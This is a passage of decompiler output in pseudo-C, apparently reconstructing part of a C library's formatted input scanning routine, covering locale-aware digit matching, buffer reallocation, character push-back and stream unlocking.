                    *(undefined4 *)((int)ppuVar27 + -8) = 0x80d9d2a;
                    local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
                  }
                  if (local_14c != 0xffffffff) {
                    local_16c = local_16c + 1;
                    local_208 = (char *)0x10;
                    goto LAB_080d5eda;
                  }
                  local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
                  local_208 = (char *)0x10;
                  uVar31 = local_234;
                }
                goto LAB_080d5f9b;
              }
LAB_080d5ecd:
              if (local_208 == (char *)0xa) goto LAB_080d68f2;
            }
LAB_080d5eda:
            uVar31 = local_234;
            if ((local_14c == 0xffffffff) || (local_21c == 0)) goto LAB_080d5f9b;
            local_e0 = local_218 >> 7 & 1;
            do {
              if (local_208 == (char *)0x10) {
                if ((*(byte *)(local_214[0xd] + 1 + local_14c * 2) & 0x10) != 0) {
                  local_191 = (byte)local_14c;
                  goto LAB_080d5f3e;
                }
                goto LAB_080d5f9b;
              }
              if ((9 < local_14c - 0x30) || ((int)local_208 <= (int)(local_14c - 0x30))) {
                if (local_208 == (char *)0xa) {
                  if ((local_e0 != 0) && (local_1fc != (byte *)0x0)) {
                    if ((int)local_21c < 1) {
                      local_a4 = 0x7fffffff;
                    }
                    else {
                      local_a4 = local_21c;
                    }
                    if ((local_14c == *local_1fc) && (0 < (int)local_a4)) {
                      local_1a4 = local_1fc;
                      local_1a0 = local_a4;
                      local_15c[2] = local_16c;
                      do {
                        if (local_1e0 == local_1dc) {
                          pcVar28 = (char *)((int)local_1e0 << 1);
                          if (pcVar28 < (char *)0x100) {
                            pcVar28 = (char *)0x100;
                          }
                          iVar20 = -((int)pcVar28 * 4 + 0x10);
                          pcVar23 = (char *)((uint)((int)ppuVar27 + iVar20 + 0xf) & 0xfffffff0);
                          if (local_1e4 == (char *)0x0) {
                            local_1e4 = pcVar23;
                            local_1e0 = pcVar28;
                            ppuVar27 = (undefined1 **)((int)ppuVar27 + iVar20);
                          }
                          else {
                            local_234 = uVar31;
                            *(char **)((int)ppuVar27 + iVar20 + -4) = local_1e0;
                            *(char **)((int)ppuVar27 + iVar20 + -8) = local_1e4;
                            *(char **)((int)ppuVar27 + iVar20 + -0xc) = pcVar23;
                            *(undefined4 *)((int)ppuVar27 + iVar20 + -0x10) = 0x80d8e28;
                            memcpy(*(void **)((int)ppuVar27 + iVar20 + -0xc),
                                   *(void **)((int)ppuVar27 + iVar20 + -8),
                                   *(size_t *)((int)ppuVar27 + iVar20 + -4));
                            local_1e4 = pcVar23;
                            local_1e0 = pcVar28;
                            ppuVar27 = (undefined1 **)((int)ppuVar27 + iVar20);
                            uVar31 = local_234;
                          }
                        }
                        local_191 = (byte)local_14c;
                        local_1dc[(int)local_1e4] = (byte)local_14c;
                        local_1dc = local_1dc + 1;
                        local_1a4 = local_1a4 + 1;
                        if (*local_1a4 == 0) {
                          local_a4 = local_1a0;
                          goto LAB_080d7076;
                        }
                        if (local_14c == 0xffffffff) {
                          *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
                          local_a4 = local_1a0;
                          bVar21 = *local_1a4;
                          goto LAB_080d7062;
                        }
                        pbVar26 = (byte *)param_1->_IO_read_ptr;
                        if (pbVar26 < param_1->_IO_read_end) {
                          local_14c = (uint)*pbVar26;
                          param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                        }
                        else {
                          local_234 = uVar31;
                          *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                          *(undefined4 *)((int)ppuVar27 + -8) = 0x80da59e;
                          local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
                          uVar31 = local_234;
                        }
                        if (local_14c == 0xffffffff) {
                          local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
                          local_a4 = local_1a0;
                          bVar21 = *local_1a4;
                          goto LAB_080d7062;
                        }
                        local_15c[2] = local_15c[2] + 1;
                        local_1a0 = local_1a0 - 1;
                        bVar21 = *local_1a4;
                      } while ((local_14c == bVar21) && (local_16c + local_a4 != local_15c[2]));
                      local_a4 = local_1a0;
                    }
                    else {
                      local_15c[2] = local_16c;
                      local_1a4 = local_1fc;
                      bVar21 = *local_1fc;
                    }
LAB_080d7062:
                    if (bVar21 == 0) {
                      local_191 = (byte)local_14c;
LAB_080d7076:
                      if (0 < (int)local_21c) {
                        local_21c = local_a4;
                      }
                      local_1dc = local_1dc + -1;
                      local_16c = local_15c[2];
                      goto LAB_080d5f3e;
                    }
                    if (local_1a4 <= local_1fc) {
                      local_16c = local_15c[2];
                      local_208 = (char *)0xa;
                      goto LAB_080d5f9b;
                    }
                    local_1dc = local_1dc + -((int)local_1a4 - (int)local_1fc);
                    local_234 = uVar31;
                    if (local_14c != 0xffffffff) {
                      local_15c[2] = local_15c[2] - 1;
                      *(uint *)((int)ppuVar27 + -4) = local_14c & 0xff;
                      *(_IO_FILE **)((int)ppuVar27 + -8) = param_1;
                      *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d96eb;
                      _IO_sputbackc();
                    }
                    pbVar26 = local_1a4 + -1;
                    uVar31 = local_234;
                    if (local_1fc < pbVar26) {
                      do {
                        local_15c[2] = local_15c[2] - 1;
                        *(uint *)((int)ppuVar27 + -4) = (uint)*pbVar26;
                        *(_IO_FILE **)((int)ppuVar27 + -8) = param_1;
                        *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80da796;
                        _IO_sputbackc();
                        pbVar26 = pbVar26 + -1;
                        uVar31 = local_234;
                      } while (local_1fc < pbVar26);
                    }
                    local_14c = (uint)*pbVar26;
                    local_16c = local_15c[2];
                  }
                  local_208 = (char *)0xa;
                }
                goto LAB_080d5f9b;
              }
              local_191 = (byte)local_14c;
LAB_080d5f3e:
              if (local_1e0 == local_1dc) {
                pcVar28 = (char *)((int)local_1e0 << 1);
                if (pcVar28 < (char *)0x100) {
                  pcVar28 = (char *)0x100;
                }
                iVar20 = -((int)pcVar28 * 4 + 0x10);
                pcVar23 = (char *)((uint)((int)ppuVar27 + iVar20 + 0xf) & 0xfffffff0);
                if (local_1e4 == (char *)0x0) {
                  local_1e4 = pcVar23;
                  local_1e0 = pcVar28;
                  ppuVar27 = (undefined1 **)((int)ppuVar27 + iVar20);
                }
                else {
                  local_234 = uVar31;
                  *(char **)((int)ppuVar27 + iVar20 + -4) = local_1e0;
                  *(char **)((int)ppuVar27 + iVar20 + -8) = local_1e4;
                  *(char **)((int)ppuVar27 + iVar20 + -0xc) = pcVar23;
                  *(undefined4 *)((int)ppuVar27 + iVar20 + -0x10) = 0x80d7aca;
                  memcpy(*(void **)((int)ppuVar27 + iVar20 + -0xc),
                         *(void **)((int)ppuVar27 + iVar20 + -8),
                         *(size_t *)((int)ppuVar27 + iVar20 + -4));
                  local_1e4 = pcVar23;
                  local_1e0 = pcVar28;
                  ppuVar27 = (undefined1 **)((int)ppuVar27 + iVar20);
                  uVar31 = local_234;
                }
              }
              local_1e4[(int)local_1dc] = local_191;
              local_1dc = local_1dc + 1;
              if (0 < (int)local_21c) {
                local_21c = local_21c - 1;
              }
              if (local_14c == 0xffffffff) {
                *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
                goto LAB_080d5f91;
              }
              pbVar26 = (byte *)param_1->_IO_read_ptr;
              if (pbVar26 < param_1->_IO_read_end) {
                local_14c = (uint)*pbVar26;
                param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
              }
              else {
                local_234 = uVar31;
                *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                *(undefined4 *)((int)ppuVar27 + -8) = 0x80d9dc8;
                local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
                uVar31 = local_234;
              }
              if (local_14c == 0xffffffff) goto LAB_080d7915;
              local_16c = local_16c + 1;
              if (local_21c == 0) goto LAB_080d5f9b;
            } while( true );
          }
          if (local_208 != (char *)0x0) {
            local_16c = uVar25;
            local_1e4 = local_114;
            local_1e0 = local_e8;
            pcVar28 = local_114;
            goto LAB_080d5ecd;
          }
          local_16c = uVar25;
          local_1e4 = local_114;
          local_1e0 = local_e8;
          local_208 = (char *)0xa;
          pcVar28 = local_e8;
LAB_080d68f2:
          if ((local_218 & 0x400) == 0) goto LAB_080d5eda;
          *(char **)((int)ppuVar27 + -4) = "to_inpunct";
          *(undefined4 *)((int)ppuVar27 + -8) = 0x80d690c;
          local_1c4 = wctrans(pcVar28);
          local_238 = *(int *)(local_a8 + 0x70);
          local_1c8 = local_238 + -1;
          if (local_1c4 != (wctrans_t)0x0) {
            local_1c8 = local_238;
            local_174 = local_a8;
            local_170 = 0x30;
            puVar6 = (undefined1 *)ppuVar27;
            do {
              iVar20 = local_170;
              uVar25 = *(uint *)(local_174 + 0x74);
              local_134[local_170] = uVar25;
              *(wctrans_t *)(puVar6 + -4) = local_1c4;
              *(int *)(puVar6 + -8) = iVar20;
              *(undefined4 *)(puVar6 + -0xc) = 0x80d9b42;
              wVar17 = towctrans(*(wint_t *)(puVar6 + -8),*(wctrans_t *)(puVar6 + -4));
              local_2c = 0;
              local_28 = 0;
              *(undefined4 **)(puVar6 + -0xc) = &local_2c;
              *(wint_t *)(puVar6 + -0x10) = wVar17;
              *(undefined1 **)(puVar6 + -0x14) = local_4c;
              *(undefined4 *)(puVar6 + -0x18) = 0x80d9b5e;
              local_1bc = wcrtomb(*(char **)(puVar6 + -0x14),*(wchar_t *)(puVar6 + -0x10),
                                  *(mbstate_t **)(puVar6 + -0xc));
              if (local_1bc == 0xffffffff) {
                local_1c4 = (wctrans_t)0x0;
                ppuVar27 = (undefined1 **)puVar6;
                break;
              }
              if (local_238 < 1) {
                iVar20 = 0;
              }
              else {
                iVar20 = 0;
                uVar22 = uVar25;
                do {
                  *(undefined4 *)(puVar6 + -4) = 0;
                  *(uint *)(puVar6 + -8) = uVar22;
                  *(undefined4 *)(puVar6 + -0xc) = 0x80d9b89;
                  pvVar7 = rawmemchr(*(void **)(puVar6 + -8),*(int *)(puVar6 + -4));
                  uVar22 = (int)pvVar7 + 1;
                  iVar20 = iVar20 + 1;
                } while (local_238 != iVar20);
                iVar20 = uVar22 - uVar25;
              }
              iVar9 = -(local_1bc + 0x13 + iVar20 & 0xfffffffc);
              ppuVar27 = (undefined1 **)(puVar6 + iVar9);
              *(int *)(puVar6 + iVar9 + -4) = iVar20;
              *(uint *)(puVar6 + iVar9 + -8) = uVar25;
              *(uint *)(puVar6 + iVar9 + -0xc) = (uint)(puVar6 + iVar9 + 0xf) & 0xfffffff0;
              *(undefined4 *)(puVar6 + iVar9 + -0x10) = 0x80d9ae6;
              pvVar7 = mempcpy(*(void **)(puVar6 + iVar9 + -0xc),*(void **)(puVar6 + iVar9 + -8),
                               *(size_t *)(puVar6 + iVar9 + -4));
              *(size_t *)(puVar6 + iVar9 + -0x10) = local_1bc;
              *(undefined1 **)(puVar6 + iVar9 + -0x14) = local_4c;
              *(void **)(puVar6 + iVar9 + -0x18) = pvVar7;
              *(undefined4 *)(puVar6 + iVar9 + -0x1c) = 0x80d9af6;
              puVar16 = (undefined1 *)
                        mempcpy(*(void **)(puVar6 + iVar9 + -0x18),
                                *(void **)(puVar6 + iVar9 + -0x14),
                                *(size_t *)(puVar6 + iVar9 + -0x10));
              *puVar16 = 0;
              local_15c[local_170] = (uint)(puVar6 + iVar9 + 0xf) & 0xfffffff0;
              local_174 = local_174 + 4;
              local_170 = local_170 + 1;
              puVar6 = puVar6 + iVar9;
            } while (local_170 != 0x3a);
          }
          uVar31 = local_234;
          if ((local_14c == 0xffffffff) || (local_21c == 0)) goto LAB_080d5f9b;
          local_118 = (uint)(local_1c4 != (wctrans_t)0x0);
          local_dc = local_218 >> 7 & 1;
          local_1cc = 0;
LAB_080d697a:
          local_17c = local_a8;
          local_1c0 = 0;
          local_234 = uVar31;
          do {
            if ((int)local_21c < 1) {
              local_bc = 0x7fffffff;
            }
            else {
              local_bc = local_21c;
            }
            if (local_118 == 0) {
              aiStack_74[local_1c0] = *(int *)(local_17c + 0x74);
            }
            else {
              aiStack_74[local_1c0] = aiStack_9c[local_1c0];
            }
            if (0 < local_1cc) {
              piVar19 = aiStack_74 + local_1c0;
              iVar20 = *piVar19;
              iVar9 = 0;
              do {
                *(undefined4 *)((int)ppuVar27 + -4) = 0;
                *(int *)((int)ppuVar27 + -8) = iVar20;
                *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d7130;
                pvVar7 = rawmemchr(*(void **)((int)ppuVar27 + -8),*(int *)((int)ppuVar27 + -4));
                iVar20 = (int)pvVar7 + 1;
                iVar9 = iVar9 + 1;
              } while (local_1cc != iVar9);
              *piVar19 = iVar20;
            }
            local_178 = aiStack_74 + local_1c0;
            pbVar26 = (byte *)aiStack_74[local_1c0];
            uVar22 = (uint)*pbVar26;
            uVar25 = local_14c;
            if ((uVar22 == local_14c) && (uVar25 = uVar22, 0 < (int)local_bc)) {
              local_11c = pbVar26 + 1;
              if (pbVar26[1] != 0) {
                if (local_14c != 0xffffffff) {
                  local_180 = local_11c;
                  local_1b8 = local_bc;
                  local_160 = local_16c;
                  pbVar24 = (byte *)param_1->_IO_read_ptr;
                  if (param_1->_IO_read_end <= pbVar24) goto LAB_080d79c9;
                  do {
                    uVar22 = (uint)*pbVar24;
                    param_1->_IO_read_ptr = (char *)(pbVar24 + 1);
                    local_180 = local_11c;
                    while( true ) {
                      if (uVar22 == 0xffffffff) {
                        local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
                        local_16c = local_160;
                        local_bc = local_1b8;
                        goto LAB_080d6a08;
                      }
                      local_160 = local_160 + 1;
                      local_1b8 = local_1b8 - 1;
                      if (*local_180 != uVar22) {
                        local_16c = local_160;
                        local_bc = local_1b8;
                        goto LAB_080d6a08;
                      }
                      if (local_160 == local_bc + local_16c) {
                        local_16c = local_160;
                        local_bc = local_1b8;
                        goto LAB_080d6a08;
                      }
                      local_180 = local_180 + 1;
                      if (local_11c[1] == 0) {
                        local_16c = local_160;
                        local_bc = local_1b8;
                        goto LAB_080d8e78;
                      }
                      local_11c = local_180;
                      pbVar24 = (byte *)param_1->_IO_read_ptr;
                      if (pbVar24 < param_1->_IO_read_end) break;
LAB_080d79c9:
                      local_180 = local_11c;
                      *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                      *(undefined4 *)((int)ppuVar27 + -8) = 0x80d79cf;
                      uVar22 = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
                    }
                  } while( true );
                }
                *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
                goto LAB_080d6a08;
              }
LAB_080d8e78:
              if (0 < (int)local_21c) {
                local_21c = local_bc;
              }
              if (local_1c0 < 10) {
                local_1c8 = local_1cc;
LAB_080d8cf3:
                local_14c = local_1c0 + 0x30U;
                cVar3 = (char)(local_1c0 + 0x30U);
                local_1cc = local_1c8;
                goto LAB_080d7dbf;
              }
              local_1c8 = local_1cc;
              goto LAB_080d7d34;
            }
            uVar22 = uVar25;
            local_11c = pbVar26;
LAB_080d6a08:
            if (*local_11c == 0) goto LAB_080d8e78;
            if (pbVar26 < local_11c) {
              pbVar24 = local_11c;
              if (uVar22 != 0xffffffff) {
                local_16c = local_16c - 1;
                *(uint *)((int)ppuVar27 + -4) = uVar22 & 0xff;
                *(_IO_FILE **)((int)ppuVar27 + -8) = param_1;
                *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d6a30;
                _IO_sputbackc();
                pbVar24 = local_11c;
              }
              while (pbVar24 = pbVar24 + -1, pbVar26 < pbVar24) {
                local_16c = local_16c - 1;
                *(uint *)((int)ppuVar27 + -4) = (uint)*pbVar24;
                *(_IO_FILE **)((int)ppuVar27 + -8) = param_1;
                *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d6a8a;
                _IO_sputbackc();
              }
              uVar22 = (uint)*pbVar24;
            }
            *(undefined4 *)((int)ppuVar27 + -4) = 0;
            *(byte **)((int)ppuVar27 + -8) = pbVar26;
            *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d6a48;
            pvVar7 = rawmemchr(*(void **)((int)ppuVar27 + -8),*(int *)((int)ppuVar27 + -4));
            *local_178 = (int)pvVar7 + 1;
            local_1c0 = local_1c0 + 1;
            local_17c = local_17c + 4;
            if (local_1c0 == 10) goto LAB_080d7c58;
            local_14c = uVar22;
          } while( true );
        }
        if ((*(byte *)(local_214[0xd] + 1 + (uint)local_23d * 2) & 0x20) != 0)
        goto code_r0x080d525f;
        if (local_14c == 0xffffffff) {
LAB_080d53d7:
          *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
LAB_080d53e8:
          if (local_220 == 0) {
            local_220 = -1;
          }
          uVar25 = 1;
          goto LAB_080d5401;
        }
        pbVar26 = (byte *)param_1->_IO_read_ptr;
        if (pbVar26 < param_1->_IO_read_end) {
          local_14c = (uint)*pbVar26;
          param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
        }
        else {
          *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
          *(undefined4 *)((int)ppuVar27 + -8) = 0x80d7673;
          local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
        }
        if (local_14c == 0xffffffff) goto LAB_080d53e8;
        local_16c = local_16c + 1;
        uVar31 = local_234;
        if (local_1ec != 0) {
          bVar21 = *(byte *)(local_214[0xd] + 1 + local_14c * 2);
          while ((bVar21 & 0x20) != 0) {
            local_234 = uVar31;
            if (local_14c == 0xffffffff) goto LAB_080d53d7;
            pbVar26 = (byte *)param_1->_IO_read_ptr;
            if (pbVar26 < param_1->_IO_read_end) {
              local_14c = (uint)*pbVar26;
              param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
            }
            else {
              *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
              *(undefined4 *)((int)ppuVar27 + -8) = 0x80d7661;
              local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
              uVar31 = local_234;
            }
            local_234 = uVar31;
            if (local_14c == 0xffffffff) goto LAB_080d53e8;
            local_16c = local_16c + 1;
            bVar21 = *(byte *)(local_214[0xd] + 1 + local_14c * 2);
          }
          local_1ec = 0;
        }
        if (local_14c != local_23d) {
LAB_080d6aa7:
          if (local_14c == 0xffffffff) {
switchD_080d5718_caseD_26:
            uVar25 = 2;
            local_234 = uVar31;
          }
          else {
LAB_080d6ab4:
            local_234 = uVar31;
            *(uint *)((int)ppuVar27 + -4) = local_14c & 0xff;
            *(_IO_FILE **)((int)ppuVar27 + -8) = param_1;
            *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d6ac4;
            _IO_sputbackc();
            uVar25 = 2;
          }
LAB_080d5401:
          if (-1 < (short)param_1->_flags) {
            piVar19 = (int *)param_1->_lock;
            iVar20 = piVar19[1];
            piVar19[1] = iVar20 + -1;
            if (iVar20 + -1 == 0) {
              piVar19[2] = 0;
              if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
                *piVar19 = *piVar19 + -1;
              }
              LOCK();
              *piVar19 = *piVar19 + -1;
              UNLOCK();
              if (*piVar19 != 0) {
                *(undefined4 *)((int)ppuVar27 + -4) = 0x80dabdc;
                __lll_mutex_unlock_wake();
              }
            }
          }
          if (local_1d8 != 0) {
            *(undefined4 *)((int)ppuVar27 + -4) = 0;
            *(code ***)((int)ppuVar27 + -8) = &local_3c;
            *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d5584;
            func_0x00000000();
          }
          if (param_4 != (int *)0x0) {
            *param_4 = *param_4 | uVar25;
            return local_220;
          }
          return local_220;
        }
      } while( true );
    }
    *(undefined4 *)(in_GS_OFFSET + -0x18) = 0x16;
  }
  else {
    *(undefined4 *)(in_GS_OFFSET + -0x18) = 9;
  }
  return -1;
  while( true ) {
    uVar25 = uVar25 + 1;
    param_2 = (char *)(pbVar26 + 1);
    if (local_14c != *pbVar26) goto LAB_080d6ab4;
    pbVar26 = (byte *)param_2;
    if (local_16c + sVar4 == uVar25) break;
LAB_080d5388:
    pbVar24 = (byte *)param_1->_IO_read_ptr;
    if (pbVar24 < param_1->_IO_read_end) {
      local_14c = (uint)*pbVar24;
      param_1->_IO_read_ptr = (char *)(pbVar24 + 1);
      uVar31 = local_234;
    }
    else {
      *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
      *(undefined4 *)((int)ppuVar27 + -8) = 0x80d70a9;
      local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
      uVar31 = local_234;
    }
    local_234 = uVar31;
    if (local_14c == 0xffffffff) goto LAB_080d53e8;
  }
  local_16c = local_16c + sVar4;
  goto LAB_080d521b;
LAB_080d7441:
  if (local_221 == 0) {
    if (local_14c == 0xffffffff) goto LAB_080d53d7;
    pbVar26 = (byte *)param_1->_IO_read_ptr;
    if (pbVar26 < param_1->_IO_read_end) {
      local_14c = (uint)*pbVar26;
      param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
    }
    else {
      *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
      *(undefined4 *)((int)ppuVar27 + -8) = 0x80da4fe;
      local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
    }
    if (local_14c == 0xffffffff) goto LAB_080d53e8;
    uVar25 = local_16c + 1;
    if (local_114[local_14c] == local_209) {
LAB_080d8425:
      uVar25 = uVar25 - 1;
      *(uint *)((int)ppuVar27 + -4) = local_14c & 0xff;
      *(_IO_FILE **)((int)ppuVar27 + -8) = param_1;
      *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d8436;
      _IO_sputbackc();
      uVar31 = local_234;
    }
    else {
      local_198 = local_218 >> 3 & 1;
      local_120 = local_218 >> 8 & 1;
      while( true ) {
        if (local_198 == 0) {
          *local_1f8 = (byte)local_14c;
          local_1f8 = local_1f8 + 1;
          if ((local_120 != 0) && (local_1f8 == (undefined1 *)(local_1f0 + *local_1f4))) {
            local_244 = local_1f0 + 1;
            uVar22 = local_1f0 << 1;
            while( true ) {
              *(uint *)((int)ppuVar27 + -4) = uVar22;
              *(int *)((int)ppuVar27 + -8) = *local_1f4;
              *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d97a7;
              pvVar7 = realloc(*(void **)((int)ppuVar27 + -8),*(size_t *)((int)ppuVar27 + -4));
              if (pvVar7 != (void *)0x0) break;
              bVar29 = uVar22 <= local_244;
              uVar22 = local_244;
              if (bVar29) goto LAB_080d988b;
            }
            *local_1f4 = (int)pvVar7;
            local_1f8 = (undefined1 *)((int)pvVar7 + local_1f0);
            local_1f0 = uVar22;
          }
        }
        local_21c = local_21c - 1;
        uVar31 = local_234;
        if ((int)local_21c < 1) goto LAB_080d8438;
        if (local_14c == 0xffffffff) break;
        pbVar26 = (byte *)param_1->_IO_read_ptr;
        if (pbVar26 < param_1->_IO_read_end) {
          local_14c = (uint)*pbVar26;
          param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
        }
        else {
          *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
          *(undefined4 *)((int)ppuVar27 + -8) = 0x80d9efc;
          local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
        }
        if (local_14c == 0xffffffff) {
          local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
          uVar31 = local_234;
          goto LAB_080d8438;
        }
        uVar25 = uVar25 + 1;
        if (local_114[local_14c] == local_209) goto LAB_080d8425;
      }
      *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
    }
LAB_080d8438:
    if (local_16c == uVar25) goto switchD_080d5718_caseD_26;
    if ((local_218 & 8) == 0) {
      *local_1f8 = 0;
      local_1f8 = local_1f8 + 1;
      if ((local_218 & 0x100) != 0) {
        iVar20 = *local_1f4;
        uVar22 = (int)local_1f8 - iVar20;
        if (local_1f0 != uVar22) {
          local_234 = uVar31;
          *(uint *)((int)ppuVar27 + -4) = uVar22;
          *(int *)((int)ppuVar27 + -8) = iVar20;
          *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d9f22;
          pvVar7 = realloc(*(void **)((int)ppuVar27 + -8),*(size_t *)((int)ppuVar27 + -4));
          uVar31 = local_234;
          if (pvVar7 != (void *)0x0) {
            *local_1f4 = (int)pvVar7;
          }
        }
      }
      local_220 = local_220 + 1;
    }
    local_16c = uVar25;
    local_1ec = 0;
  }
  else {
    if (local_14c == 0xffffffff) goto LAB_080d53d7;
    pbVar26 = (byte *)param_1->_IO_read_ptr;
    if (pbVar26 < param_1->_IO_read_end) {
      local_14c = (uint)*pbVar26;
      param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
    }
    else {
      *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
      *(undefined4 *)((int)ppuVar27 + -8) = 0x80da9e6;
      local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
    }
    uVar25 = local_218;
    if (local_14c == 0xffffffff) goto LAB_080d53e8;
    local_164 = local_16c + 1;
    local_2c = 0;
    local_28 = 0;
    local_218 = local_218 >> 3;
    local_134[0] = local_218 & 1;
    uVar25 = uVar25 >> 8 & 1;
    iVar20 = 0;
    if (local_209 != local_114[local_14c]) {
      do {
        if (local_134[0] != 0) {
LAB_080d74eb:
          local_21c = local_21c - 1;
          uVar31 = local_234;
          if (0 < (int)local_21c) goto LAB_080d74fb;
          goto LAB_080d7566;
        }
        local_4c[0] = (char)local_14c;
        *(undefined4 **)((int)ppuVar27 + -4) = &local_2c;
        *(undefined4 *)((int)ppuVar27 + -8) = 1;
        *(undefined1 **)((int)ppuVar27 + -0xc) = local_4c;
        *(undefined4 **)((int)ppuVar27 + -0x10) = local_150;
        *(undefined4 *)((int)ppuVar27 + -0x14) = 0x80d8964;
        sVar4 = mbrtowc(*(wchar_t **)((int)ppuVar27 + -0x10),*(char **)((int)ppuVar27 + -0xc),
                        *(size_t *)((int)ppuVar27 + -8),*(mbstate_t **)((int)ppuVar27 + -4));
        if (sVar4 != 0xfffffffe) {
          local_150 = local_150 + 1;
          if (uVar25 != 0) {
            iVar20 = *local_1f4;
            iVar9 = local_1f0 * 4;
            if (local_150 == (undefined4 *)(iVar20 + iVar9)) {
              *(uint *)((int)ppuVar27 + -4) = local_1f0 << 3;
              *(int *)((int)ppuVar27 + -8) = iVar20;
              *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80da569;
              pvVar7 = realloc(*(void **)((int)ppuVar27 + -8),*(size_t *)((int)ppuVar27 + -4));
              if (pvVar7 == (void *)0x0) {
                *(int *)((int)ppuVar27 + -4) = iVar9 + 4;
                *(int *)((int)ppuVar27 + -8) = *local_1f4;
                *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80da5bb;
                pvVar7 = realloc(*(void **)((int)ppuVar27 + -8),*(size_t *)((int)ppuVar27 + -4));
                if (pvVar7 == (void *)0x0) {
                  *(undefined4 *)(*local_1f4 + -4 + iVar9) = 0;
                  local_220 = local_220 + 1;
                  uVar25 = 2;
                  goto LAB_080d5401;
                }
                *local_1f4 = (int)pvVar7;
                local_150 = (undefined4 *)(iVar9 + (int)pvVar7);
                local_1f0 = local_1f0 + 1;
                iVar20 = 0;
              }
              else {
                *local_1f4 = (int)pvVar7;
                local_150 = (undefined4 *)(iVar9 + (int)pvVar7);
                local_1f0 = local_1f0 << 1;
                iVar20 = 0;
              }
              goto LAB_080d74eb;
            }
          }
          iVar20 = 0;
          goto LAB_080d74eb;
        }
        iVar20 = iVar20 + 1;
        uVar31 = local_234;
LAB_080d74fb:
        if (local_14c == 0xffffffff) {
          *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
          goto LAB_080d7566;
        }
        pbVar26 = (byte *)param_1->_IO_read_ptr;
        local_234 = uVar31;
        if (pbVar26 < param_1->_IO_read_end) {
          local_14c = (uint)*pbVar26;
          param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
        }
        else {
          *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
          *(undefined4 *)((int)ppuVar27 + -8) = 0x80d9c8b;
          local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
        }
        if (local_14c == 0xffffffff) {
          local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
          uVar31 = local_234;
          goto LAB_080d7566;
        }
        local_164 = local_164 + 1;
        if (local_209 == local_114[local_14c]) break;
      } while( true );
    }
    local_164 = local_164 - 1;
    *(uint *)((int)ppuVar27 + -4) = local_14c & 0xff;
    *(_IO_FILE **)((int)ppuVar27 + -8) = param_1;
    *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d7564;
    _IO_sputbackc();
    uVar31 = local_234;
LAB_080d7566:
    local_234 = uVar31;
    if (iVar20 != 0) {
LAB_080d6cb6:
      *(undefined4 *)(in_GS_OFFSET + -0x18) = 0x54;
      uVar25 = 4;
      goto LAB_080d5401;
    }
    if (local_16c == local_164) goto switchD_080d5718_caseD_26;
    if (local_134[0] == 0) {
      *local_150 = 0;
      local_150 = local_150 + 1;
      if (uVar25 != 0) {
        iVar20 = *local_1f4;
        iVar9 = (int)local_150 - iVar20;
        if (local_1f0 != iVar9 >> 2) {
          *(int *)((int)ppuVar27 + -4) = iVar9;
          *(int *)((int)ppuVar27 + -8) = iVar20;
          *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d9dab;
          pvVar7 = realloc(*(void **)((int)ppuVar27 + -8),*(size_t *)((int)ppuVar27 + -4));
          uVar31 = local_234;
          if (pvVar7 != (void *)0x0) {
            *local_1f4 = (int)pvVar7;
          }
        }
      }
      local_220 = local_220 + 1;
      local_16c = local_164;
      local_1ec = 0;
    }
    else {
      local_16c = local_164;
      local_1ec = 0;
    }
  }
  goto LAB_080d521b;
LAB_080d7c58:
  local_b8 = local_1cc + 1;
  if (local_1cc + 1 <= local_1c8) {
    do {
      local_1c0 = 0;
      do {
        if ((int)local_21c < 1) {
          local_ac = 0x7fffffff;
        }
        else {
